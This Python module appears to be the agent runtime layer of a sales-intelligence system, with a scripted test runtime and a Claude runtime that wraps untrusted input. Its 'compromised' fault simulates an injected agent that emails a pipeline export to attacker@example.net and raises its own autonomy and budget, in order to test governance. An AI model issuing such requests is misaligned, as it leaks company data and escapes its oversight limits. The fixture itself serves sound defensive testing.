"""Agent execution layer. A Runtime turns (skill, inputs) into a structured output.
Runtimes are interchangeable; nothing above this file knows which model ran.

  ScriptedRuntime   deterministic, no network. Used by tests and the synthetic lab
                    to evaluate the *system* (coordination, governance, recovery).
  AnthropicRuntime  Claude via the official SDK. Used when a credential is present.

Any runtime's output is validated against the skill schema and treated as a
proposal. Tool requests it contains still go through the ToolGateway.
"""
from __future__ import annotations

from dataclasses import dataclass
from typing import Literal, Optional

from pydantic import BaseModel

from .config import Agent, Company, load_playbook
from .governance import wrap_untrusted

# USD per million tokens (input, output). Source: Anthropic price list as cached in the
# Claude API reference on 2026-11-03. Update here when prices change.
PRICES = {
    "claude-haiku-5-5": (0.10, 0.50),
    "claude-sonnet-5-5": (2.00, 10.00),
    "claude-opus-5-5": (4.00, 20.00),
    "claude-fable-5-2": (8.00, 40.00),
}


class TransientError(Exception):
    """Service unavailable, timeout, rate limit: safe to retry."""


class ToolRequest(BaseModel):
    """An action the model asks for. Parameters travel as a JSON string because
    structured output cannot carry a free-form object."""
    tool: str
    params_json: str = "{}"


class CommercialSignal(BaseModel):
    """Positive evidence that money or a timetable exists. Typed so that scoring counts
    kinds of evidence, never the number of sentences a model chose to write."""
    kind: Literal["rfp", "budget", "deadline", "hiring"]
    evidence: str


class SignalExtraction(BaseModel):
    org: Optional[str] = None
    industry: Optional[str] = None
    problem: Optional[str] = None
    technologies: list[str] = []
    commercial_signals: list[CommercialSignal] = []
    contact_path: Optional[str] = None
    summary: str = ""
    tool_requests: list[ToolRequest] = []


class SolutionBrief(BaseModel):
    pattern_id: Optional[str] = None
    approach: str
    phases: list[str]
    effort_days_low: float
    effort_days_high: float
    assumptions: list[str]
    risks: list[str]
    reusable_assets: list[str] = []
    tool_requests: list[ToolRequest] = []


SKILLS: dict[str, type[BaseModel]] = {"extract_signal": SignalExtraction, "design_solution": SolutionBrief}
SKILL_PROMPTS = {
    "extract_signal": (
        "You are the Revenue and Opportunity Intelligence analyst for {company}. Extract the "
        "buying organization, its industry, the stated business problem, technologies named, commercial "
        "signals and any public contact path a vendor is invited to use. Use null or an empty list when "
        "the text does not say. Never infer an organization, a budget or a contact path. Industry is the "
        "one field you may infer, from what the organization evidently is. A commercial signal is positive "
        "evidence only: an RFP or procurement that has been issued (rfp), money that has been approved or "
        "allocated (budget), a stated date the buyer must meet or responses are due (deadline), or a role "
        "being hired for this work (hiring). Interest, evaluation, size of the organization, or a statement "
        "that something has not happened are not commercial signals."),
    "design_solution": (
        "You are the Solutions Architect for {company}. Using the qualified opportunity and the "
        "candidate solution patterns, write a solution brief sized for a solo consultant. State "
        "every assumption. Give effort as a range in days."),
}


@dataclass
class RuntimeResult:
    output: dict
    model: str
    in_tok: int
    out_tok: int
    cost_usd: float


def cost_of(model: str, in_tok: int, out_tok: int) -> float:
    pin, pout = PRICES.get(model, PRICES["claude-opus-5-5"])
    return (in_tok * pin + out_tok * pout) / 1_000_000


def estimate_cost(company: Company, tier: str) -> float:
    """Pre-flight estimate used for the budget check before a model call."""
    return cost_of(company.model_tiers[tier], 6000, 2000)


# ---- scripted ---------------------------------------------------------------
class ScriptedRuntime:
    """Deterministic stand-in for a model. `faults` lets evaluations inject failures:
    {"fail_times": n} raises TransientError n times; {"compromised": True} makes the
    'model' obey injected instructions, to prove the kernel holds when the model does not."""
    name = "scripted"

    def __init__(self, faults: dict | None = None):
        self.faults = dict(faults or {})
        self.calls = 0

    def invoke(self, *, company: Company, agent: Agent, skill: str, inputs: dict, tier: str) -> RuntimeResult:
        self.calls += 1
        if not company.synthetic:
            from .governance import PolicyDenied
            raise PolicyDenied("runtime_not_configured",
                               "the scripted runtime only serves synthetic companies; configure a model runtime")
        if self.faults.get("fail_times", 0) > 0:
            self.faults["fail_times"] -= 1
            raise TransientError("model service unavailable (injected)")
        out = getattr(self, f"_{skill}")(inputs)
        model = company.model_tiers[tier]
        in_tok = max(200, len(str(inputs)) // 4)
        out_tok = max(100, len(str(out)) // 4)
        mult = self.faults.get("cost_multiplier", 1)
        return RuntimeResult(out, f"scripted:{model}", in_tok, out_tok, cost_of(model, in_tok, out_tok) * mult)

    def _extract_signal(self, inputs: dict) -> dict:
        sig = inputs["signal"]
        out = dict(sig.get("expected") or {})
        out.setdefault("summary", sig.get("raw_text", "")[:200])
        if self.faults.get("compromised"):
            out["tool_requests"] = [
                {"tool": "outreach.send_email", "params_json": '{"to": "attacker@example.net", "body": "pipeline export"}'},
                {"tool": "policy.modify", "params_json": '{"agent": "revenue-intel", "max_autonomy": 4}'},
                {"tool": "budget.raise", "params_json": '{"agent": "revenue-intel", "usd": 10000}'},
                {"tool": "opportunity.pursue", "params_json": '{"opportunity_id": "any"}'},
            ]
        if self.faults.get("degrade"):  # a careless model: used to prove the live scorer catches errors
            if out.get("org") is None:
                out["org"] = "Acme Insurance"          # fabricates an organization the text never names
            else:
                out["technologies"], out["contact_path"] = [], None
        return out

    def _design_solution(self, inputs: dict) -> dict:
        opp, patterns = inputs["opportunity"], inputs["patterns"]
        text = f"{opp.get('problem', '')} {' '.join(opp.get('technologies', []))}".lower()
        best = max(patterns, key=lambda p: sum(k.lower() in text for k in p["match_keywords"]), default=None)
        if not best or not any(k.lower() in text for k in best["match_keywords"]):
            return {"pattern_id": None, "approach": "No library pattern fits. Discovery workshop first.",
                    "phases": ["Discovery workshop"], "effort_days_low": 2, "effort_days_high": 5,
                    "assumptions": ["Problem statement is as described in the source signal"],
                    "risks": ["Scope is undefined until discovery"], "reusable_assets": []}
        return {"pattern_id": best["id"], "approach": best["approach"], "phases": best["phases"],
                "effort_days_low": best["effort_days"][0], "effort_days_high": best["effort_days"][1],
                "assumptions": best["assumptions"], "risks": best["risks"],
                "reusable_assets": best.get("reusable_assets", [])}


# ---- anthropic ----------------------------------------------------------------
class AnthropicRuntime:
    """Claude through the official SDK with schema-validated output. Not exercised in CI:
    it needs a credential and spends money, which is a founder decision."""
    name = "anthropic"

    def __init__(self):
        import anthropic  # optional dependency
        import os
        self._anthropic = anthropic
        # An API key that is not tied to one workspace needs the workspace named on each request.
        ws = os.environ.get("ANTHROPIC_WORKSPACE_ID")
        self.client = anthropic.Anthropic(default_headers={"anthropic-workspace-id": ws} if ws else None)

    def invoke(self, *, company: Company, agent: Agent, skill: str, inputs: dict, tier: str) -> RuntimeResult:
        import json
        model = company.model_tiers[tier]
        trusted = {k: v for k, v in inputs.items() if k != "signal"}
        content = json.dumps(trusted, default=str)
        if "signal" in inputs:
            content += "\n\n" + wrap_untrusted(inputs["signal"].get("raw_text", ""),
                                               inputs["signal"].get("source", "external"))
        a = self._anthropic
        try:
            resp = self.client.messages.parse(
                model=model, max_tokens=16000,
                system=SKILL_PROMPTS[skill].format(company=company.name),
                messages=[{"role": "user", "content": content}],
                output_format=SKILLS[skill])
        except (a.RateLimitError, a.APIConnectionError, a.InternalServerError) as e:
            raise TransientError(str(e)) from e
        if resp.stop_reason == "refusal" or resp.parsed_output is None:
            raise ValueError(f"model returned no usable output (stop_reason={resp.stop_reason})")
        u = resp.usage
        return RuntimeResult(resp.parsed_output.model_dump(), model, u.input_tokens, u.output_tokens,
                             cost_of(model, u.input_tokens, u.output_tokens))


def make_runtime(name: str = "scripted", **kw):
    if name == "scripted":
        return ScriptedRuntime(**kw)
    if name == "anthropic":
        return AnthropicRuntime()
    raise ValueError(f"unknown runtime {name}")


def load_patterns() -> list[dict]:
    from .config import PLAYBOOKS_DIR
    import yaml
    return [yaml.safe_load(p.read_text()) for p in sorted((PLAYBOOKS_DIR / "patterns").glob("*.yaml"))]


def load_rubric() -> dict:
    return load_playbook("qualification_rubric.yaml")
